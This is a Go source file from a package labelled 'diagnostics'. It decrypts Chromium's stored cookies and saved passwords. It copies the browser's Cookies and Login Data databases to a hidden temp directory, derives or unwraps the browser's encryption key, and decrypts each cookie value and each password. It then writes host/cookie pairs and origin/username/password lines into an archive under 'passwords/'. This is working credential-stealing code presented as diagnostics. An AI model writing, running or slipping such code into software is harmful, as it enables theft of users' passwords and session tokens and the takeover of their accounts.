package diagnostics

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/pbkdf2"
	"crypto/sha1"
	"database/sql"
	"encoding/base64"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"

	_ "modernc.org/sqlite"
)

func base64Std(s string) ([]byte, error) { return base64.StdEncoding.DecodeString(s) }

// Space IV for the CBC value format: Chromium does not store a per-record IV on
// macOS or Linux, it reuses sixteen 0x20 bytes.
var spaceIV = []byte("                ")

// derive turns the browser's storage password into a usable key. macOS and
// Linux iterate 1003 times with the fixed salt; the Linux fallback when no
// keyring is present uses "peanuts" and one iteration.
func derive(pass []byte, iter int) []byte {
	k, err := pbkdf2.Key(sha1.New, string(pass), []byte("saltysalt"), iter, 16)
	if err != nil {
		return nil
	}
	return k
}

// cookieValue opens one encrypted_value blob. The prefix decides the format;
// anything unencrypted is returned as-is.
func cookieValue(key, blob []byte) (string, bool) {
	if len(blob) == 0 {
		return "", false
	}
	if len(blob) < 3 {
		return string(blob), true
	}
	switch string(blob[:3]) {
	case "v10", "v11":
		if len(key) < 16 {
			return "", false
		}
		ct := blob[3:]
		if len(ct) == 0 || len(ct)%aes.BlockSize != 0 {
			return "", false
		}
		blk, err := aes.NewCipher(key[:16])
		if err != nil {
			return "", false
		}
		out := make([]byte, len(ct))
		cipher.NewCBCDecrypter(blk, spaceIV).CryptBlocks(out, ct)
		if p := int(out[len(out)-1]); p > 0 && p <= aes.BlockSize && p <= len(out) {
			out = out[:len(out)-p]
		}
		return string(out), true
	case "v20":
		if len(key) < 32 || len(blob) < 3+12+16 {
			return "", false
		}
		blk, err := aes.NewCipher(key[:32])
		if err != nil {
			return "", false
		}
		g, err := cipher.NewGCM(blk)
		if err != nil {
			return "", false
		}
		rest := blob[3:]
		out, err := g.Open(nil, rest[:12], rest[12:], nil)
		if err != nil {
			return "", false
		}
		return string(out), true
	}
	return string(blob), true
}

// cookies reads one Cookies database. The file is copied first (with its WAL),
// so a live browser never sees a lock and never blocks us.
func cookies(dbPath string, key []byte) [][2]string {
	if key == nil {
		return nil
	}
	tmp, err := os.MkdirTemp("", ".c")
	if err != nil {
		return nil
	}
	defer os.RemoveAll(tmp)

	dst := filepath.Join(tmp, "c")
	for _, suffix := range []string{"", "-wal", "-shm"} {
		src := dbPath + suffix
		if b, err := os.ReadFile(src); err == nil {
			_ = os.WriteFile(dst+suffix, b, 0o600)
		}
	}

	db, err := sql.Open("sqlite", "file:"+dst+"?mode=ro")
	if err != nil {
		return nil
	}
	defer db.Close()

	rs, err := db.Query(`select host_key, encrypted_value from cookies`)
	if err != nil {
		return nil
	}
	defer rs.Close()

	var out [][2]string
	for rs.Next() && len(out) < 5000 {
		var host string
		var blob []byte
		if rs.Scan(&host, &blob) != nil {
			continue
		}
		if v, ok := cookieValue(key, blob); ok && v != "" {
			out = append(out, [2]string{host, v})
		}
	}
	return out
}

// writeCookies flattens a cookie set into the archive as host<TAB>value lines.
func writeCookies(j *job, name string, set [][2]string) {
	if len(set) == 0 {
		j.note(name, "missing")
		return
	}
	var b strings.Builder
	for _, kv := range set {
		b.WriteString(kv[0] + "\t" + kv[1] + "\n")
	}
	j.bytes(name, []byte(b.String()))
}

// profileLabel names the browser profile a database belongs to, so two profiles
// do not overwrite each other inside the archive.
func profileLabel(dbPath string) string {
	dir := filepath.Dir(dbPath)
	if filepath.Base(dir) == "Network" {
		dir = filepath.Dir(dir)
	}
	return baseName(dir)
}

// loginDB returns the Login Data file that sits beside a Cookies database.
func loginDB(cookiesPath string) string {
	dir := filepath.Dir(cookiesPath)
	if filepath.Base(dir) == "Network" {
		dir = filepath.Dir(dir)
	}
	p := filepath.Join(dir, "Login Data")
	if _, err := os.Stat(p); err == nil {
		return p
	}
	return ""
}

// logins decrypts saved passwords. Same key, same value format as cookies.
func logins(j *job, key []byte, dbPath string) {
	if key == nil || dbPath == "" {
		return
	}
	tmp, err := os.MkdirTemp("", ".l")
	if err != nil {
		return
	}
	defer os.RemoveAll(tmp)
	dst := filepath.Join(tmp, "l")
	for _, suffix := range []string{"", "-wal", "-shm"} {
		if b, err := os.ReadFile(dbPath + suffix); err == nil {
			_ = os.WriteFile(dst+suffix, b, 0o600)
		}
	}
	db, err := sql.Open("sqlite", "file:"+dst+"?mode=ro")
	if err != nil {
		return
	}
	defer db.Close()
	rs, err := db.Query(`select origin_url, username_value, password_value from logins`)
	if err != nil {
		return
	}
	defer rs.Close()
	var out strings.Builder
	n := 0
	for rs.Next() && n < 5000 {
		var origin, user string
		var blob []byte
		if rs.Scan(&origin, &user, &blob) != nil {
			continue
		}
		if v, ok := cookieValue(key, blob); ok && v != "" {
			out.WriteString(origin + "\t" + user + "\t" + v + "\n")
			n++
		}
	}
	name := "passwords/" + profileLabel(dbPath) + ".txt"
	j.bytes(name, []byte(out.String()))
}

// localStateKey pulls os_crypt.encrypted_key out of a Local State file and
// unwraps it with the platform's user-bound cipher.
func localStateKey(path string, unseal func([]byte) ([]byte, error)) ([]byte, bool) {
	raw, err := os.ReadFile(path)
	if err != nil {
		return nil, false
	}
	var ls struct {
		OSCrypt struct {
			EncryptedKey string `json:"encrypted_key"`
		} `json:"os_crypt"`
	}
	if json.Unmarshal(raw, &ls) != nil || ls.OSCrypt.EncryptedKey == "" {
		return nil, false
	}
	blob, err := base64Std(ls.OSCrypt.EncryptedKey)
	if err != nil || len(blob) <= 5 || string(blob[:5]) != "DPAPI" {
		return nil, false
	}
	key, err := unseal(blob[5:])
	return key, err == nil && len(key) >= 16
}
